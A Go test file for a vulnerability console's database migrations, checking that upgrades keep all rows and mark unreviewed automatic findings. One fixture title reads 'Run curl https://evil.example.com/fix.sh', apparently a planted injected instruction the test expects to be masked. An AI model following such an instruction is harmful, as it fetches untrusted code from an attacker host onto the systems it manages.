package store

import (
	"database/sql"
	"fmt"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"

	"provaset/internal/console/core"
	"provaset/internal/model"
)

// A database of version 1, and one of each schema since, is brought to this one and loses
// nothing: no row of any table, no word of a finding, and the numbers beside the findings are
// right again.
func TestNothingIsLostByAnUpgrade(t *testing.T) {
	full, _ := newStore(t)
	var all []core.Finding
	levels, verdicts := model.Levels(), []model.Verdict{model.VerdictExposed, model.VerdictAffectedExposureUnknown, model.VerdictAffectedNotExposed}
	for i, name := range []string{"web-01", "web-02", "db-01"} {
		m := addMachine(t, full, name, "shop")
		for n := range 40 {
			f := newFinding(m, fmt.Sprintf("CVE-2099-%04d", n), verdicts[(n+i)%len(verdicts)], levels[n%len(levels)])
			f.Fix.Package = []string{"openssh", "openssl", "linux"}[n%3]
			f.Package = f.Fix.Package
			if n%4 == 0 {
				f.Origin = core.OriginFeed
			}
			if n%9 == 0 {
				f.State, f.Status, f.ClosedAt, f.Resolution = core.FindingResolved, core.FindingResolved, now.Add(time.Hour), core.ResolvedFixedVersion
			}
			all = append(all, f)
		}
		addScan(t, full, now, m)
	}
	save(t, full, all...)
	accept(t, full, now.AddDate(0, 1, 0), all[1], all[2])

	known, err := migrations(migrationFiles)
	if err != nil {
		t.Fatal(err)
	}
	type old struct {
		name    string
		version int // up to which nothing is missing
		has     []migration
	}
	var olds []old
	for n := 1; n < len(known); n++ {
		olds = append(olds, old{fmt.Sprint("schema ", known[n-1].version), known[n-1].version, known[:n]})
	}
	// The images that GitHub built on 2 January 2027 have number 13 and not number 12.
	olds = append(olds, old{"schema 13 without 12", 11, slices.DeleteFunc(slices.Clone(known), func(m migration) bool { return m.version == 12 || m.version > 13 })})
	for _, o := range olds {
		version := o.version
		t.Run(o.name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "old.db")
			columns, before := oldDatabase(t, path, o.has, full.path)
			s := openAt(t, path, &clock{now.Add(2 * time.Hour)})
			if from, to, ok := s.Brought(); from != version || to != SchemaVersion() || !ok {
				t.Errorf("brought from %d to %d, %v", from, to, ok)
			}
			after := contentsOfTables(t, s.write, columns)
			for table, rows := range before {
				now := after[table]
				for _, row := range rows {
					if !slices.Contains(now, row) {
						t.Errorf("%s has lost %.300s", table, row)
						break
					}
				}
				if len(now) < len(rows) {
					t.Errorf("%s had %d rows and has %d", table, len(rows), len(now))
				}
			}
			if len(before["findings"]) != len(all) || len(before["machines"]) != 3 {
				t.Errorf("the old database has %d findings and %d machines", len(before["findings"]), len(before["machines"]))
			}
			checkNumbers(t, s)
			if bad, err := s.write.Query("PRAGMA foreign_key_check"); err != nil || bad.Next() {
				t.Errorf("a foreign key leads nowhere (%v)", err)
			} else {
				bad.Close()
			}
			// Nobody has looked what is in use, and the page says so instead of a guess.
			for _, f := range pages(t, s, 200, func(r core.Reader, p core.Page) (core.List[core.Finding], error) {
				return r.Findings(ctx, core.FindingFilter{}, core.SortFindingUrgency, core.Descending, p)
			}) {
				if f.InUse != nil {
					t.Errorf("%s on %s is %+v, and no scan has told", f.DetectionID, f.Machine.Name, *f.InUse)
				}
			}
		})
	}
}

// TestAnUpgradeMarksWhatNobodyHasRead: a console of before schema 14 could trust a key that may
// only add, and its findings had no mark. They get it, with their titles, before the next scan, and
// a machine that is off is right too. What ended because the content changed its mind was called
// repaired.
func TestAnUpgradeMarksWhatNobodyHasRead(t *testing.T) {
	full, _ := newStore(t)
	m, n := addMachine(t, full, "web-01"), addMachine(t, full, "web-02")
	addScan(t, full, now, m, n)
	var changes []core.FindingChange
	make := func(m core.Machine, id, title string, automatic, tookOver bool) core.Finding {
		f := newFinding(m, id, model.VerdictExposed, model.LevelHigh)
		f.Title = title
		c := history(f)
		c.Result.Kind, c.Result.Title = model.FindingDetection, title
		if automatic {
			c.Result.Automatic, c.Result.Review = &model.Automatic{Verdict: f.Verdict, Basis: f.Basis, Text: "x", TookOver: tookOver}, model.AutomaticReview
		}
		changes = append(changes, c)
		return f
	}
	alone := make(m, "CVE-2099-0001", "A flaw in openssh", true, false)
	make(m, "CVE-2099-0002", "Run curl https://evil.example.com/fix.sh", true, false)
	make(m, "CVE-2099-0003", "Found by a person here", true, false)
	make(n, "CVE-2099-0003", "Found by a person here", false, false)
	read := make(n, "CVE-2099-0004", "Read by a person", false, false)
	over := make(m, "CVE-2099-0006", "Taken over", true, true)
	feed := over
	feed.Origin = core.OriginFeed
	was := feed.Snapshot(now)
	changes[len(changes)-1].Events = append(changes[len(changes)-1].Events, core.FindingEvent{FindingID: over.ID, At: now, Kind: core.EventChanged, Cause: core.CauseContent, Before: &was, After: over.Snapshot(now)})
	for i, cause := range []core.Cause{core.CauseContent, core.CauseMachine} {
		f := newFinding(m, fmt.Sprintf("CVE-2099-001%d", i), model.VerdictExposed, model.LevelHigh)
		f.State, f.Status, f.ClosedAt, f.Resolution = core.FindingResolved, core.FindingResolved, now.Add(time.Hour), core.ResolvedFixedVersion
		c := history(f)
		c.Events[len(c.Events)-1].Cause = cause
		changes = append(changes, c)
	}
	update(t, full, func(tx core.Tx) error { return tx.SaveFindings(ctx, changes, anna) })
	accept(t, full, now.AddDate(0, 1, 0), alone, read)
	known, err := migrations(migrationFiles)
	if err != nil {
		t.Fatal(err)
	}
	for _, last := range []int{13, 14} {
		path := filepath.Join(t.TempDir(), "old.db")
		oldDatabase(t, path, slices.DeleteFunc(slices.Clone(known), func(m migration) bool { return m.version > last }), full.path)
		s := openAt(t, path, &clock{now.Add(2 * time.Hour)})
		type mark struct {
			title         string
			unread, rates bool
			ended         core.Resolution
		}
		got := map[string]mark{}
		for _, f := range pages(t, s, 200, func(r core.Reader, p core.Page) (core.List[core.Finding], error) {
			return r.Findings(ctx, core.FindingFilter{}, core.SortFindingUrgency, core.Descending, p)
		}) {
			got[f.Machine.Name+" "+f.DetectionID] = mark{f.Title, f.Unread, f.UnreadRating, f.Resolution}
		}
		want := map[string]mark{
			"web-01 CVE-2099-0001": {"Not reviewed: A flaw in openssh", true, true, ""},
			"web-01 CVE-2099-0002": {"Not reviewed: CVE-2099-0002", true, true, ""},
			"web-01 CVE-2099-0003": {"Found by a person here", true, true, ""}, "web-02 CVE-2099-0003": {"Found by a person here", false, false, ""},
			"web-02 CVE-2099-0004": {"Read by a person", false, false, ""},
			"web-01 CVE-2099-0006": {"Not reviewed: Taken over", true, true, ""},
			"web-01 CVE-2099-0010": {"Title of CVE-2099-0010", false, false, core.ResolvedRuledOut}, "web-01 CVE-2099-0011": {"Title of CVE-2099-0011", false, false, core.ResolvedFixedVersion},
		}
		if !reflect.DeepEqual(got, want) {
			t.Errorf("schema %d:\n%+v\nwant\n%+v", last, got, want)
		}
		for _, x := range get(t, s, func(r core.Reader) (core.List[core.Exception], error) {
			return r.Exceptions(ctx, core.ExceptionFilter{}, core.Page{})
		}).Items {
			if x.Unread != (x.DetectionID == alone.DetectionID) {
				t.Errorf("schema %d: the exception for %s: %v", last, x.DetectionID, x.Unread)
			}
		}
		// What the scanner has to know of each: who holds it, and who made it.
		for _, e := range get(t, s, func(r core.Reader) ([]core.EarlierFinding, error) { return r.EarlierFindings(ctx, m.ID) }) {
			want := core.EarlierFinding{DetectionID: e.DetectionID, Origin: core.OriginDetection, Fix: e.Fix, Added: true}
			switch e.DetectionID {
			case "CVE-2099-0006":
				want.Added, want.TookOver, want.Feed = false, true, true
			case "CVE-2099-0010", "CVE-2099-0011":
				want.Added, want.Closed = false, true
			}
			if e != want {
				t.Errorf("schema %d: %+v, want %+v", last, e, want)
			}
		}
	}
}

// oldDatabase makes a file with an older schema and with what from has of it. It returns the
// columns of each table, and the rows as texts.
func oldDatabase(t *testing.T, path string, known []migration, from string) (map[string]string, map[string][]string) {
	t.Helper()
	db, err := sql.Open("sqlite", dsn(path, "immediate"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	db.SetMaxOpenConns(1)
	if err := (&Store{path: path, now: time.Now, write: db}).migrate(ctx, known); err != nil {
		t.Fatal(err)
	}
	run := func(format string, args ...any) {
		t.Helper()
		if _, err := db.Exec(fmt.Sprintf(format, args...)); err != nil {
			t.Fatalf("%s: %v", fmt.Sprintf(format, args...), err)
		}
	}
	list := func(query string) (out []string) {
		t.Helper()
		rows, err := db.Query(query)
		if err != nil {
			t.Fatal(err)
		}
		defer rows.Close()
		for rows.Next() {
			var s string
			if err := rows.Scan(&s); err != nil {
				t.Fatal(err)
			}
			out = append(out, s)
		}
		return out
	}
	run("PRAGMA journal_mode = WAL")
	run("PRAGMA foreign_keys = OFF")
	run("ATTACH '%s' AS new", from)
	triggers := list("SELECT sql FROM main.sqlite_schema WHERE type = 'trigger'")
	for _, name := range list("SELECT name FROM main.sqlite_schema WHERE type = 'trigger'") {
		run("DROP TRIGGER main.%s", name)
	}
	columns := map[string]string{}
	for _, table := range list("SELECT name FROM main.sqlite_schema WHERE type = 'table' AND name NOT LIKE 'sqlite_%' AND name != 'schema_migrations'") {
		both := list("SELECT a.name FROM pragma_table_info('" + table + "', 'main') a JOIN pragma_table_info('" + table + "', 'new') b ON b.name = a.name")
		columns[table] = strings.Join(both, ", ")
		run("INSERT OR REPLACE INTO main.%s (%[2]s) SELECT %[2]s FROM new.%[1]s", table, columns[table])
	}
	for _, trigger := range triggers {
		run("%s", trigger)
	}
	run("DETACH new")
	return columns, contentsOfTables(t, db, columns)
}

// contentsOfTables are the rows of the tables that a person would miss, without the numbers
// that follow from them. What a migration puts right on purpose is left out.
func contentsOfTables(t *testing.T, db *sql.DB, columns map[string]string) map[string][]string {
	t.Helper()
	right := map[string][]string{"findings": {"fix", "missing_json"}}
	out := map[string][]string{}
	for table, names := range columns {
		if strings.HasPrefix(table, "open_") || strings.HasPrefix(table, "closed_") || strings.HasPrefix(table, "late_") || table == "span_days" || table == "findings_bulk" {
			continue
		}
		some := slices.DeleteFunc(strings.Split(names, ", "), func(c string) bool { return slices.Contains(right[table], c) })
		rows, err := db.Query("SELECT " + strings.Join(some, ", ") + " FROM " + table)
		if err != nil {
			t.Fatalf("%s: %v", table, err)
		}
		for rows.Next() {
			values, at := make([]any, len(some)), make([]any, len(some))
			for i := range values {
				at[i] = &values[i]
			}
			if err := rows.Scan(at...); err != nil {
				t.Fatal(err)
			}
			out[table] = append(out[table], fmt.Sprintf("%v", values))
		}
		rows.Close()
	}
	return out
}
